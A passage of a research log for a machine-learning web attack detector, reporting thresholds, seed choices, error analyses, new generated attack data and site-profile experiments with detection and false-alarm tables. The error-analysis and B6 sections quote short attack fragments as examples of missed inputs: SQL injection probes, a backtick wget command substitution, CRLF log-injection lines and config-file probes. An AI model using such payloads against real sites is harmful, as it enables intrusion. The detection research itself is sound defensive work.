- **1% of the distinct values is few values.** The 38,000 normal requests have only 3,269–4,817
  distinct top values, so the threshold is the 33rd–49th highest value. In seeds 2027, 2029 and
  2030 this part is filled by the image-server values of one site (query values such as
  `is{$b$6/optimized/360546_fpx.tif}`; each image number is its own distinct value) at logits
  5.7–6.7, so these values set the threshold (5.7–6.1). Seed 2026 scores them lower, and its 1%
  line falls among short comparison values (`<=462`, `>=22---<=250`) at 0.36. Seed 2028 (4.75) has
  other values there (`50%-74%||75%-99%`, ad and XML values).
- Score distributions (logits): the 99th percentile of the distinct normal values is 0.31 for seed
  2026 and 4.72–6.07 for the others; the 1st percentile of the attack requests is 6.48 (others
  4.68–9.88). So seed 2026 is not less sure about attacks; its threshold is lower because no block
  of near-copies sits at its 1% line. The top-1% values of the seeds overlap little (Jaccard
  0.01–0.29).
- **Consequence:** the distinct method counts each value once, but many near-copies of one site
  (values that differ only in digits) can still set the threshold. The higher thresholds of three
  seeds, and so part of their low injected-test false alarms, come from one validation site. A
  distinct key with digits as `0` would be a new threshold rule and must be tested on validation;
  it is not done here.

### The seed choice (validation only)

Rule: the highest validation detection (option C, distinct) at the seed's own threshold; seeds
within 0.05 points tie, then the lower validation false alarms, then the threshold closest to the
median threshold (5.70).

| Seed | Validation detection | Validation false alarms | Threshold |
|---|---|---|---|
| **2026** | **99.65** | 0.31 | 0.36 |
| 2027 | 98.55 | 0.12 | 6.08 |
| 2028 | 99.33 | 0.22 | 4.75 |
| 2029 | 99.52 | 0.19 | 5.93 |
| 2030 | 98.92 | 0.16 | 5.70 |

Seed 2026 is 0.13 points ahead of seed 2029, so there is no tie: **seed 2026** is the final CNN.
`cnn_final.py` copies its weights, epoch table and score files into `cnn-final-val30/` (the format
of `cnn_train.py`, one seed; no training, no new scoring) and records the seed table. The rule
takes the seed with the lowest threshold, which is the seed with the most injected-test false
alarms in step 2.

### Results (option C, distinct, validation threshold)

Final CNN against the linear model of the same split and the same seed (`seeds-v5-val30`, seed
2026). Detection / false alarms in %:

| Set | Linear, seed 2026 | Final CNN | CNN AUC (linear) | CNN det. at 1% on the set (linear) |
|---|---|---|---|---|
| Validation | 98.99 / 1.00 | 99.65 / 0.31 | 0.9995 (0.9992) | – |
| Injected test | 99.27 / 0.49 | 99.68 / **1.53** | 0.9995 (0.9993) | – |
| CSIC 2010 | 19.62 / 0.06 | 18.52 / 0.05 | 0.7075 (0.7213) | 24.54 (19.99) |
| SR-BH 2020, X-WAD labels | 45.57 / 0.41 | 58.68 / 0.72 | 0.9171 (0.9394) | 63.88 (54.35) |
| SR-BH 2020, original labels | 50.26 / 7.83 | 65.40 / 9.73 | 0.8619 (0.8706) | 6.19 (10.87) |
| ECML/PKDD 2007 | 93.61 / 12.65 | 93.18 / 15.28 | 0.9630 (0.9668) | 72.37 (63.07) |
| ModSec-WP | 93.66 / 0.56 | 87.65 / 3.48 | 0.9785 (0.9864) | 83.59 (94.30) |
| ATRDF 2023 | 40.48 / 0.08 | 52.81 / 0.00 | 0.8118 (0.8381) | 60.02 (41.57) |
| ModSecurity logs (detection) | 31.63 | 45.61 | – | – |

- Per type, linear → CNN: ATRDF cmdi 46.9 → 100, log4shell 34.5 → 62.2, sqli 63.3 → 82.4; SR-BH
  X-WAD sqli 61.3 → 82.7, cmdi 80.1 → 94.5; ECML ldapi 96.3 → 80.3; ModSec-WP "other" (the
  XML-RPC login attempts) 99.1 → 18.9, sqli 96.2 → 99.0.
- With its low threshold, seed 2026 keeps the ECML detection (unlike the 5-seed mean of step 2),
  but it has more false alarms on ECML, ModSec-WP and the injected test.

### Rules beside the final CNN

`cnn_rules.py --run cnn-final-val30` (`cnn-final-val30-deser-rule`; the injected test from
`v5-cnn-combo-val30`, seed 2026). Detection / false alarms in %:

| Set | Rule alone | Final CNN | CNN OR deser rule | CNN OR deser OR path rule | Linear seed 2026 OR deser OR path rule |
|---|---|---|---|---|---|
| Injected test | 1.35 / 1.27 | 99.68 / 1.53 | – | 99.68 / 1.60 | 99.27 / 1.75 |
| CSIC 2010 | 0 / 0 | 18.52 / 0.05 | 18.52 / 0.05 | 23.47 / 0.05 | 24.58 / 0.06 |
| SR-BH 2020, X-WAD labels | 0 / 0 | 58.68 / 0.72 | 58.68 / 0.72 | 59.19 / 0.80 | 46.09 / 0.49 |
| ECML/PKDD 2007 | 0 / 0 | 93.18 / 15.28 | 93.18 / 15.28 | 93.36 / 17.49 | 93.77 / 14.89 |
| ModSec-WP | 0 / 0 | 87.65 / 3.48 | 87.65 / 3.48 | 87.65 / 3.50 | 93.66 / 0.57 |
| ATRDF | 20.68 / 0 | 52.81 / 0.00 | **73.50 / 0.00** | 73.50 / 0.00 | 61.16 / 0.08 |
| ModSecurity logs (attacks only) | 0.03 | 45.61 | 45.62 | 92.24 | 91.36 |

ATRDF per type, CNN → CNN OR deser rule: "other" (the pickle cookies, 13,954) 0.16% → 99.92%;
cmdi 100%, path traversal 100%, sqli 82.4%, log4shell 62.2%, xss 50.2%, crlf 0.35% (the rule adds
nothing there). On the injected test, most deser-rule alarms are also CNN alarms, so the rules add
only 0.07 points to the CNN (1.53 → 1.60) and 1.26 points to the linear model.

### Against open-appsec (sample)

`compare_openappsec.py --analyze-only --cnn-run cnn-final-val30 --deser-rule`
(`openappsec-compare-cnn-final-rules`), on the same 55,000 sampled requests. The table is in the
[open-appsec comparison](openappsec-comparison.md#final-cnn-with-the-rules). At open-appsec's High+
false alarms, the CNN OR both rules finds 81.5% of ATRDF (v5 OR both rules 82.4%, open-appsec
63.9%), 97.2% of ModSec-WP (95.0%; 86.7%) and 65.4% of SR-BH X-WAD (55.8%; 63.2%).

### Decision: the main system

The rule, set before the choice: the recommended main system becomes "final CNN + deser rule +
path rule" only if step 1 finds no defect, AND the final CNN's injected-test false alarms are not
clearly higher than the new-split linear model's (step 2: 0.43%, seeds 0.27–0.51, spread 0.24),
AND its injected-test detection is not lower (99.16%).

- Step 1: no defect (above).
- Detection: 99.68%, not lower. Passes.
- False alarms: **1.53%**, above all five linear seeds, and 1.10 points above their mean (more
  than the spread). **Clearly higher: fails.**

So **linear v5 + deser rule + path rule (`baseline-v5`) stays the main system.** The final CNN is
an evaluated second model. Its trade-offs, against the linear model of the same seed: much more on
ATRDF (52.8% against 40.5%; with the rules 73.5% against 61.2%), SR-BH (X-WAD 58.7% against 45.6%)
and the ModSecurity logs (45.6% against 31.6%); less on CSIC (18.5% against 19.6%) and ModSec-WP
(87.7% against 93.7%, with 3.48% false alarms against 0.56%); more ECML false alarms (15.3% against
12.6%). With both rules, the injected-test false alarms of the two systems are close (1.60%
against 1.75% for the same seed), because the deserialization rule gives most of them; the rule
above compares the models alone, as in step 2.

Time and memory (each job alone, limit 8 GB): validation analysis 111 s (3.8 GB), `cnn_final.py` a
few seconds, `cnn_rules.py` 118 s (1.7 GB), open-appsec sample 88 s (0.2 GB).

## Threshold key "shape" (digits as `0`)

Script `scripts/threshold_shape.py`, output `threshold-shape-v1`. **Validation only**; no test set
was read. Option C, the 10 linear seed models (`seeds-v5`: 15,000 normal validation requests;
`seeds-v5-val30`: 38,000).

The method "shape" is the method "distinct", but each run of digits in the key is one `0`. So
`is{$b$6/optimized/360546_fpx.tif}` and `is{$b$6/optimized/12_fpx.tif}` are one value. The goal:
near-copies of one site cannot fill the 1% line (the finding of the final CNN, above).

Measures: the threshold spread over 200 resamples of the validation sites (bootstrap); the gap
between the thresholds of two halves of the sites; the false alarms and detection on validation
and on the other half.

Rule, set before the run: keep "shape" when, in both seed runs, the bootstrap spread is lower than
with "distinct" for at least 4 of 5 seeds, the mean half gap is lower, and the mean validation
false alarms stay at most 2.5%.

| Seed run | Seeds with lower spread | Mean half gap (distinct → shape) | Validation false alarms | Validation detection | Passes |
|---|---|---|---|---|---|
| `seeds-v5` | 1/5 | 0.35 → 0.32 | 0.92% → 0.92% | 98.79% → 98.76% | no |
| `seeds-v5-val30` | 5/5 | 0.12 → 0.10 | 1.27% → 0.91% | 98.90% → 98.83% | yes |

**Decision: not kept. The method "distinct" stays.** For the linear model the change is small: on
the v5 split, 4 of 5 seeds have the same threshold with both keys (within 0.01), and the spread
is lower for only one seed. On the val30 split it helps a little (lower spread in all seeds;
seed 2028 has 0.96% validation false alarms instead of 2.01%), but the rule needs both splits. The near-copy effect was
found with the CNN; the linear model scores these values lower, so they seldom reach its 1% line.
The method "request" has the largest spread (bootstrap 0.26–0.50 against 0.09–0.25).

Time: 17 s and 38 s of scoring (5 models each), 1–2 minutes in all.

## Error analysis of the main system

Script `scripts/error_analysis.py`, output `error-analysis-v5`. Main system: `baseline-v5`
(option C, validation threshold 1.2875) OR path rule OR deserialization rule. The model scores
come from the saved evaluation files; the deserialization rule runs again. The totals are the
same as in the main table. Each set has a seeded sample of 15 misses and 15 false alarms, and
each miss has a rough syntax group (a regex sort, not a detector).

**Caution:** these are test sets. The findings may guide new generated training data by category
only (as B5 did). A change is judged on validation with the seed rule, and the report must say
that these sets were looked at.

| Set | Detection | False alarms | Largest misses (missed / attacks) | What the samples show |
|---|---|---|---|---|
| CSIC | 24.6% | 0.05% | 18,901 / 25,065 (no attack types) | 17,560 misses (93%) have no attack syntax: wrong values, not injections |
| SR-BH X-WAD | 44.0% | 0.40% | sqli 102,910 / 250,311; x-wad 90,626 / 126,003; other 70,668 / 76,653; crlf 17,200 / 19,738 | SQL probes in the path (`||sleep+15`, a single `(` or `;`); URLs inside paths; x-wad requests that look normal. Some "normal" requests have `sleep(15)` in the path (label noise both ways) |
| ECML | 93.0% | 13.31% | cmdi 451 / 2,302 | False alarms: model 3,854, path rule 805; random synthetic values with attack words (`boot.ini`, `passwd`, `union`) and quotes or backslashes |
| ModSec-WP | 93.2% | 0.55% | sqli 515 / 12,820; cmdi 480 / 1,257; xss 217 / 1,586 | Plugin-specific commands (`field:exec:sysinfo`); XSS fragments (`<a`, `<strike`); a long `UNION ALL SELECT 7844,7844,…` at −1.89; the sqlmap User-Agent |
| ATRDF | 59.6% | 0.05% | crlf 7,127 / 7,142; sqli 6,000 / 13,974; xss 5,664 / 11,352; log4shell 4,645 / 6,862; cmdi 3,702 / 6,977 | CRLF log lines (`5416\nSIGNIN: user …`); tautologies with words (`x' or 'Name'='Name`); Jinja template payloads; log4shell added to `Accept-Encoding`; sampled XSS misses have no payload in the request (path `/forum`, empty body) |
| ModSecurity logs | 91.3% | – | other 2,709 / 50,613; cmdi 1,922 / 5,018 | Config-file probes (`/.env.sample/`, `/config/parameters.yml`); backtick commands (`` `/bin/wget http://…` ``) |

Causes, from most to least fixable:

1. **Line breaks are invisible.** The normalization changes `\r` and `\n` to a space, and the
   training set has only 12 CRLF attack values. About 24,300 misses are CRLF (ATRDF 7,127,
   SR-BH 17,200). Fix: keep a visible line-break mark in a new normalization version, and
   generate CRLF and log-injection values.
2. **Training gaps by syntax:** SQL tautologies with words, sqlmap-style probes (`ELT(…)`,
   `HAVING n=m`), command substitution (backticks, `$(…)`), template injection. Fix: generated
   values (a step B6), with the same keep rule as B4 and B5.
3. **A short payload in a long or repeated value** (log4shell in `Accept-Encoding`, a long
   `UNION SELECT` with many numbers). Known since v3; the B3 parts were not kept.
4. **Scanner marks and config-file probes** (sqlmap User-Agent, `.env.sample`). Rule
   extensions are possible, but these test sets would then be seen.
5. **Not fixable by the model:** CSIC wrong values (only a site profile can see them); requests
   with no payload (ATRDF samples); label noise (SR-BH); ECML synthetic normal values.

Time: 3 minutes in all (SR-BH 75 s, ATRDF 72 s).

## Step B6: line breaks and syntax gaps

On 9 December 2026 (night plan, step 1). The [error analysis](#error-analysis-of-the-main-system)
found two causes of misses that generated training data can fix: CRLF injection is invisible
(normalization 2 changes a line break to a space), and syntax gaps (SQL with words, out-of-band
commands, template injection). Step B6 adds normalization version 3 and new attack values.

**Caveat.** The four kinds come from an error analysis of test-set misses (ATRDF, SR-BH, ModSec
logs). So the gains on the test sets are optimistic. The values come from public knowledge of the
forms (`scripts/b6_samples.py` reads no file). They use reserved hosts only, and the only commands
are harmless network tools (`wget`, `curl`, `nslookup`, `dig`, `ping`) to reserved hosts. A value
is removed when a test-set field has the same text or the same skeleton.

### Normalization version 3

A run of white space that has `\r` or `\n` becomes one `\n` mark; other runs become one space.
Versions 1 and 2 do not change, so the old models score as before. The character analyzer of
scikit-learn joins only runs of two or more white-space characters, so one `\n` stays a feature
(`a\nb` and `a b` give different features; a test checks this).

### The new values

`data/processed/common/b6-attack-values-v1/manifest.json` (label 1; split by skeleton as for the
other attack values).

| Kind (attack type) | Forms | Made | Removed: same skeleton as a test field | Removed: already an attack value | Kept | Train / val / test split |
|---|---|---|---|---|---|---|
| `crlf` (crlf) | header injection, log lines, response splitting; raw, `%0d%0a`, double-encoded | 3,000 | 0 | 0 | 3,000 | 2,387 / 307 / 306 |
| `sqli-word` (sqli) | word tautologies (`x' or 'a'='a`), sqlmap-style probes, UNION with repeated columns | 4,000 | 10 | 0 | 3,990 | 3,220 / 379 / 391 |
| `cmd-oob` (cmdi) | backticks, `$(…)`, separators; out-of-band calls to reserved hosts | 3,000 | 0 | 0 | 3,000 | 2,388 / 295 / 317 |
| `ssti` (ssti) | arithmetic probes, Jinja, other template engines | 2,000 | 1 | 3 | 1,996 | 1,593 / 199 / 204 |

`training-set-v6` = `training-set-v5` + 19,176 attack rows (origins `b6-crlf`, `b6-sqli`, `b6-cmd`,
`b6-ssti`; each train-split value twice, in locations from a fixed table per kind): 1,598,714
normal and 208,142 attack rows. Checks (tests): without the B6 rows, the training rows are those
of the build without B6, and the validation and injected-test requests are the same. The val split
(1,180 values) is the **B6 check set**: one validation-site request for each value (reporting
only). Time: values 2.5 minutes, build 9.3 minutes, feature cache 3.3 minutes, 5 seeds with
scoring 13.3 minutes (memory limit 8 GB).

### Decision rule (set before the run)

v6 replaces v5 only if all are true ("clear" as in `compare_ablations.py`: at least 4 of 5 seeds
have the sign of the mean, and the mean is larger than the v5 seed spread):

- (a) the B6 check-set detection rises clearly;
- (b) the validation detection does not fall clearly;
- (c) the validation false alarms (normal and swap) do not rise clearly;
- (d) the B4 and B5 check sets are not clearly worse;
- (e) guard: the injected-test false alarms of the model are not clearly higher than v5, and stay
  at most 1.0%.

### Linear model: v6 against v5 (5 seeds, option C)

`seeds-v6` (preset `v6`: the v5 setting on `training-set-v6` with normalization 3) against
`seeds-v5`, paired by seed (`v6-vs-v5`, and `v6-vs-v5-request` for the method request). Each
cell: the mean of the 5 seeds (lowest–highest), in %.

| Set | Detection v5 | Detection v6 | False alarms v5 | False alarms v6 | AUC v5 | AUC v6 |
|---|---|---|---|---|---|---|
| Validation | 98.79 (98.64–99.01) | 98.74 (98.41–98.92) | 0.92 (0.38–1.67) | 2.01 (1.85–2.10) | 0.9986 | 0.9983 |
| Injected test | 99.06 (98.93–99.29) | 99.09 (98.77–99.25) | 0.28 (0.19–0.34) | 0.41 (0.31–0.61) | 0.9991 | 0.9991 |
| CSIC 2010 | 19.36 (18.79–19.68) | **23.11 (22.21–23.73)** | 0.04 (0.03–0.05) | 0.03 (0.02–0.04) | 0.7116 | 0.7462 |
| SR-BH 2020 | 48.57 (43.71–53.60) | 56.26 (54.84–58.05) | 7.00 (6.35–7.70) | 7.51 (7.09–8.00) | 0.8567 | 0.8847 |
| SR-BH 2020, X-WAD labels | 43.51 (39.24–47.95) | 49.77 (48.31–51.55) | 0.33 (0.25–0.43) | 0.39 (0.33–0.47) | 0.9170 | 0.9514 |
| ECML/PKDD 2007 | 92.27 (91.24–93.39) | 91.91 (90.15–92.77) | 11.72 (10.90–12.95) | 10.84 (9.83–12.27) | 0.9622 | 0.9635 |
| ModSec-WP | 91.57 (84.49–93.51) | 92.82 (91.87–93.60) | 0.40 (0.28–0.54) | 0.36 (0.19–0.46) | 0.9884 | 0.9837 |
| ATRDF 2023 | 39.50 (38.96–40.04) | **45.60 (44.04–46.32)** | 0.04 (0.01–0.10) | **1.37 (0.95–1.78)** | 0.8076 | 0.8684 |
| ModSecurity logs (body logged) | 31.47 (28.74–35.57) | **44.69 (40.97–58.27)** | – | – | – | – |

**Bold**: clear effect. Effects (v6 minus v5, points, option C, method distinct):

- **Validation:** detection −0.05 (not clear); false alarms +1.09 on normal and +0.94 on swap
  requests, 5 of 5 seeds, but not clear (the v5 spread is 1.29 and 1.34). With the method request:
  detection −0.39, false alarms +0.08 (both not clear).
- **Injected test:** detection +0.03, false alarms +0.12 (5 of 5 seeds; v5 spread 0.15; not clear).
- **Clear gains:** ATRDF +6.10 (cmdi +53.1, crlf +9.4), CSIC +3.76, ModSec logs +13.22, ECML
  detection at 1% on the set +5.83. SR-BH X-WAD +6.25 (5 of 5 seeds; not clear: the v5 spread is
  8.7).
- **Clear losses:** ATRDF false alarms +1.33; per type ATRDF log4shell −8.7, ModSec-WP cmdi −12.5
  and xss −1.4 (5 of 5 each).

### The check sets

`check_set_scores.py` with the runs `seeds-v5 seeds-v6` (option C, distinct; share above the
validation threshold of each seed).

| Check set | v5 | v6 | Effect |
|---|---|---|---|
| B6 `crlf` (307 requests) | 8.0 (1.9–16.3) | 97.9 (96.7–98.4) | **+89.9** (5/5) |
| B6 `sqli-word` (379) | 85.7 (84.4–87.3) | 95.0 (92.9–96.0) | **+9.3** (5/5) |
| B6 `cmd-oob` (295) | 54.1 (49.8–60.3) | 97.2 (96.3–98.0) | **+43.1** (5/5) |
| B6 `ssti` (199) | 65.8 (62.8–69.8) | 90.8 (88.9–92.5) | **+25.0** (5/5) |
| B6 all (1,180) | 54.2 (50.9–59.2) | 95.6 (94.1–96.3) | **+41.4** (5/5) |
| B4 cmdi and log4shell (detection) | 97.0 (96.6–97.6) | 96.3 (95.0–97.2) | −0.7 (5/5; spread 1.0; not clear) |
| B5 normal values (false alarms) | 1.0 (0.5–1.6) | 1.7 (1.6–1.8) | +0.7 (5/5; spread 1.1; not clear) |

The B6 check values come from the same generator as the training values (other skeletons), so
this shows that the forms were learned, not that real traffic is fixed.

### B6 decision

**Kept by the written rule: v6 replaces v5 as the main linear setting.** (a) passes clearly;
(b)–(e) find no clear loss; the injected-test false alarms of the 5 seeds are 0.31–0.61%.

**Warning.** The validation false alarms rose in every seed: all five v6 seeds (1.85–2.10%) are
above all five v5 seeds (0.38–1.67%). The rule does not call it clear only because two v5 seeds
are high, so the v5 spread is large. The same holds, smaller, for the injected test, the B4 check
set and the B5 check set (5 of 5 seeds each, all below the spread). So v6 buys the new detection
with about 1 point more validation false alarms. The user should check this before the course
report changes.

Where the new false alarms come from (seed 2026, 15,000 normal validation requests; a scratch
diagnosis, no output folder): v6 has 66 new false alarms and clears 15. Only 4 of the 66 have a
line break in the top field, so normalization 3 is not the cause. The others are normal text with
SQL-like words, which the `sqli-word` values made stronger: the cookie
`(min-width: 1024px) and (max-aspect-ratio: 1/1)` of one site (27 requests),
`br:profile:order lookup,…`, `regular login|incorrect username or password,…`, and the paths
`/c/` and `/var`. A possible next step (not run): normal values with such words (as in B5), tested
on validation with the same rule.

```bash
.venv/bin/python -I scripts/b6_samples.py                                  # 2.5 minutes
.venv/bin/python -I scripts/build_training_set.py --version v6
.venv/bin/python -I scripts/feature_cache.py build --set training-set-v6 --norm-version 3 --workers 3
.venv/bin/python -I scripts/seed_runs.py --preset v6 --workers 3
C=".venv/bin/python -I scripts/compare_ablations.py --base seeds-v5"
$C --name v6-vs-v5 --runs seeds-v6
$C --name v6-vs-v5-request --method request --runs seeds-v6
S=".venv/bin/python -I scripts/check_set_scores.py --set training-set-v6 --runs seeds-v5 seeds-v6"
$S --name b6-check-set --check-file b6-check-requests.jsonl.gz
$S --name b4-check-set-v6
$S --name b5-check-set-v6 --check-file b5-check-requests.jsonl.gz
```

## Baseline v6

On 9 December 2026. Step B6 was kept, so `baseline-v6` is the main linear model:
`train_model.py --version v6` (the v5 setting with normalization 3 on `training-set-v6`, seed
2026). It has the threshold and the validation results of seed 2026 of `seeds-v6`. The numbers
come from `baseline-v6/manifest.json`, `baseline-v6/eval/`, `deser-rule-v1-v6/`,
`openappsec-compare-v6-rules/` and `error-analysis-v6/`.

Time (memory limit 8 GB): training 25 minutes with 1 worker, evaluation 8.6 minutes, rules 2.7,
open-appsec sample 1.4 and error analysis 3.0 minutes.

**Validation** (option C, threshold 1.216): detection 98.80%, false alarms 1.85% on untouched and
1.64% on swap requests, AUC 0.9984 (v5: threshold 1.288, 98.77%, 1.51%, 1.51%, 0.9985).

### Final model `baseline-v6` (seed 2026)

Option C, detection / false alarms at the validation threshold, on the whole test sets. One model,
so read it with the seed table above.

| Test set | v5 C | v6 C | v6 AUC (v5) | v6 det. at 1% on the set (v5) | v6 B | v6 C OR path rule (v5) |
|---|---|---|---|---|---|---|
| Injected test | 99.00 / 0.30 | 99.25 / 0.39 | 0.9993 (0.9992) | – | 99.36 / 0.47 | – |
| ModSec-WP | 93.21 / 0.54 | 92.74 / 0.46 | 0.9827 (0.9898) | 93.88 (93.87) | 93.36 / 0.66 | 92.74 / 0.47 (93.21 / 0.55) |
| ECML/PKDD 2007 | 92.82 / 11.01 | 92.37 / 9.84 | 0.9678 (0.9656) | 69.84 (62.59) | 89.34 / 9.94 | 92.59 / 12.18 (93.02 / 13.31) |
| SR-BH 2020, X-WAD labels | 43.49 / 0.32 | 51.55 / 0.47 | 0.9553 (0.9419) | 57.42 (54.53) | 53.75 / 0.57 | 52.06 / 0.55 (44.01 / 0.40) |
| SR-BH 2020, original labels | 48.57 / 6.97 | 58.05 / 8.00 | 0.8893 (0.8739) | 12.38 (11.35) | 60.16 / 8.66 | 58.71 / 8.06 (49.25 / 7.04) |
| ATRDF | 38.96 / 0.05 | 46.12 / 1.78 | 0.8486 (0.7811) | 43.87 (40.17) | 45.51 / 2.46 | 46.12 / 1.78 (38.96 / 0.05) |
| CSIC 2010 | 19.64 / 0.05 | 23.73 / 0.03 | 0.7718 (0.7393) | 24.46 (21.46) | 24.19 / 0.04 | 28.69 / 0.03 (24.59 / 0.05) |
| ModSecurity logs (attacks only, body logged) | 30.14 | 58.27 | – | – | 65.89 | 92.48 (91.24) |

- Per attack type (option C, v5 → v6): ATRDF cmdi 46.9 → 100, crlf 0.2 → 12.7, sqli 57.1 → 62.7,
  log4shell 32.3 → 24.2; SR-BH cmdi 80.3 → 87.9, crlf 12.9 → 26.1, sqli 58.9 → 71.0; ModSec-WP
  cmdi 61.8 → 48.3 (cause not studied: a test set); ECML ldapi 95.6 → 91.7.
- **ATRDF false alarms 0.05% → 1.78%** (6,971 requests): almost all have a path
  `/login/admin/password/<number>`. The `sqli-word` values (login bypass forms) probably gave
  `admin` and `password` attack weight.
- **ATRDF CRLF stays low** (12.7%): the ATRDF CRLF requests are log-injection lines
  (`8177\nSET TOKEN: … user Bain`). The line break is now seen, but the text after it is a normal
  log line, so the score stays low.

### Rules beside `baseline-v6`

`deser_rules.py --model baseline-v6` (`deser-rule-v1-v6`). Detection / false alarms in %. The rules
did not change, so their own alarms are those of v5 (rule alone: injected test 1.35 / 1.27, ATRDF
20.68 / 0).

| Set | v6 | v6 OR deser rule | v6 OR deser OR path rule | v5 OR deser OR path rule |
|---|---|---|---|---|
| Validation | 98.80 / 1.85 | 98.80 / 1.85 | 98.81 / 1.85 | 98.79 / 1.51 |
| Injected test | 99.25 / 0.39 | 99.25 / 1.65 | 99.25 / 1.65 | 99.00 / 1.57 |
| ModSec-WP | 92.74 / 0.46 | 92.74 / 0.46 | 92.74 / 0.47 | 93.21 / 0.55 |
| ECML/PKDD 2007 | 92.37 / 9.84 | 92.37 / 9.84 | 92.59 / 12.18 | 93.02 / 13.31 |
| SR-BH 2020, X-WAD labels | 51.55 / 0.47 | 51.55 / 0.47 | 52.06 / 0.55 | 44.01 / 0.40 |
| ATRDF | 46.12 / 1.78 | **66.80 / 1.78** | 66.80 / 1.78 | 59.64 / 0.05 |
| CSIC 2010 | 23.73 / 0.03 | 23.73 / 0.03 | 28.69 / 0.03 | 24.59 / 0.05 |
| ModSecurity logs (attacks only) | 58.27 | 58.28 | 92.48 | 91.26 |

### Against open-appsec (sample)

`compare_openappsec.py --analyze-only --model baseline-v6 --deser-rule`
(`openappsec-compare-v6-rules`), the same 55,000 sampled requests. Detection at open-appsec's
High+ false alarms, v5 → v6 (model OR both rules; open-appsec High+ in brackets): ATRDF 82.4 →
80.7 (63.9), ModSec-WP 95.0 → 95.6 (86.7), SR-BH X-WAD 55.8 → 58.7 (63.2), SR-BH original 64.4 →
66.9 (68.4), CSIC 28.2 → 31.0 (20.8); ECML model alone 44.7 → 52.6 (20.2). In the ATRDF sample at
the validation threshold, v6 OR deser rule finds 62.8% with 1.98% false alarms (v5 54.5% with
0.02%): cmdi 100% (v5 45.9%), crlf 13.8% (0%), sqli 60.8% (54.4%), log4shell 26.8% (36.5%).

### Error analysis of the main system with v6

`error_analysis.py --model baseline-v6 --name error-analysis-v6`; main system = `baseline-v6` OR
path rule OR deser rule.

| Set | Detection v5 → v6 | False alarms v5 → v6 | Main change in the misses (v5 → v6) |
|---|---|---|---|
| CSIC | 24.6 → 28.7 | 0.05 → 0.03 | misses 18,901 → 17,875 (still 93% plain wrong values) |
| SR-BH X-WAD | 44.0 → 52.1 | 0.40 → 0.55 | sqli 102,910 → 72,674; cmdi 4,341 → 2,660; crlf 17,200 → 14,595; model false alarms 1,288 → 1,896 (1,593 on paths) |
| ECML | 93.0 → 92.6 | 13.31 → 12.18 | ldapi 95 → 180; model false alarms 3,854 → 3,444 |
| ModSec-WP | 93.2 → 92.7 | 0.55 → 0.47 | cmdi 480 → 650; sqli 515 → 421 |
| ATRDF | 59.6 → 66.8 | 0.05 → 1.78 | cmdi 3,702 → 0; crlf 7,127 → 6,237; sqli 6,000 → 5,214; log4shell 4,645 → 5,201 |
| ModSecurity logs | 91.3 → 92.5 | – | other 2,709 → 2,030 |

```bash
.venv/bin/python -I scripts/train_model.py --version v6 --workers 1        # 25 minutes
.venv/bin/python -I scripts/evaluate_model.py --model baseline-v6 --workers 2
.venv/bin/python -I scripts/deser_rules.py --model baseline-v6 --name deser-rule-v1-v6 --workers 2
.venv/bin/python -I scripts/compare_openappsec.py --analyze-only --model baseline-v6 --deser-rule \
  --results-name openappsec-compare-v6-rules
.venv/bin/python -I scripts/error_analysis.py --model baseline-v6 --name error-analysis-v6
```

## A stricter deserialization rule

On 9 December 2026 (night plan, step 2). Script `scripts/deser_strict.py`, output
`deser-strict-v1`. **No test set was read.** The deserialization rule alarms on every Java object
stream; on the injected test most of its false alarms come from one site's real Java cookie. The
variant "plain-data" alarms on a Java stream only when a class name is outside a short list of plain
JDK data classes (boxed numbers, `String`, common collections, `Date`, `BigInteger`, arrays;
gadget containers such as `PriorityQueue` are not on the list). The other formats do not change.

Rule (set before the run): keep "plain-data" only if the normal traffic has Java streams that it
clears (fewer false alarms), and the detection of the B4 deserialization check set does not fall.

Normal traffic: all requests of the non-test open-appsec sites. The rule is not trained, so the
training sites are fair evidence too: 794,077 requests of training-split sites and 110,065 of
validation-split sites (more than the planned 53,000 validation normals).

| Data | Requests | Rule alarms | "plain-data" alarms |
|---|---|---|---|
| Training-split sites | 794,077 | 3 (one site, a JSON `description` field; not Java) | 3 |
| Validation-split sites | 110,065 | 0 | 0 |
| B4 deserialization check set (attacks) | 160 | 85.0% detection | 82.5% detection |

**Decision: no change.** The normal traffic has no Java stream, so there is no evidence for the
variant, and it loses 4 of the 160 check attacks. The real Java cookie is seen only in the
injected test (a test set), so it must not set the rule. Time: 14 minutes.

## Site profile (stage 2) prototype

On 9 December 2026 (night plan, step 3). Script `scripts/site_profile.py`, outputs
`site-profile-v1` and `site-profile-v2`; the design is in [site profile](site-profile.md).
**Validation sites only.** Stage 2 runs after `baseline-v6`: a profile of each validation site,
learned from the first half of its requests (55,011 requests, 80 sites), keeps the number of
learning requests that had each (location, shape) value (shape = the normalized value with digits
as `0`). An alarm is removed when every field above the threshold has a profile count of at least
k. Evaluation: 40,000 normal requests and 15,000 injected attack requests from the second halves.

Rule (set before the run, k = 3): keep as an option if the false alarms fall by at least a third,
the detection falls by at most 0.5 points, and the poisoning check hides no attack.

| k | False alarms | Detection | Detection, poisoned profile | Poisoned attacks hidden (of 110) |
|---|---|---|---|---|
| model alone | 2.07% | 98.93% | – | – |
| 2 | 0.68% | 98.93% | 98.17% | 109 |
| 3 | 0.69% | 98.93% | 98.17% | 109 |
| 5 | 0.72% | 98.93% | 98.17% | 109 |
| 10 | 0.76% | 98.93% | 98.93% | 0 |

Poisoning (v2): 110 of the evaluation attack requests are each copied 5 times into the learning
half of their own site (550 requests, 1% of the learning half), as when an attacker sends the
request during learning.

**Decision: not kept.** Without poisoning the profile removes two thirds of the false alarms with
no detection loss. But 109 of the 110 poisoned attacks (all that the model finds) are hidden,
because the profile counts requests, not sources: one attacker who sends a request 5 times makes
it "known". k = 10 hides none here only because the attacker sent 5 copies. The cleared false
alarms are also concentrated: of about 550 cleared alarms, 430 are on one site and 74 on another. A safe
profile needs the number of distinct sources (and trusted sources), which these data do not have.

**Fault in the first run.** `site-profile-v1` put the 5 copies at random sites and locations, so
they almost never reached the attacked site, and its rule ("detection falls by at most 1 point")
could not fail with 0.7% poisoned attacks. That run said "keep". v2 fixes the check (same site,
same request) and uses the rule of the approved plan ("must not be hidden"). Time: 6.5 minutes per
run.

## Site profile v2

On 9 December 2026 (approved plan "site profile v2"). Scripts `scripts/site_profile_data.py`,
`scripts/site_profile_lib.py`, `scripts/site_profile_eval.py` and
`scripts/site_profile_testsets.py` and `scripts/site_profile_openappsec.py`; the design, the features F0–F5 and the mechanisms M1–M5 are
in [site profile](site-profile.md#version-2-which-features-and-which-mechanism). **Validation
decides; the test sets are reported after the decision.**

Data: 80 validation sites, learning half 55,011 and evaluation half 55,054 normal requests;
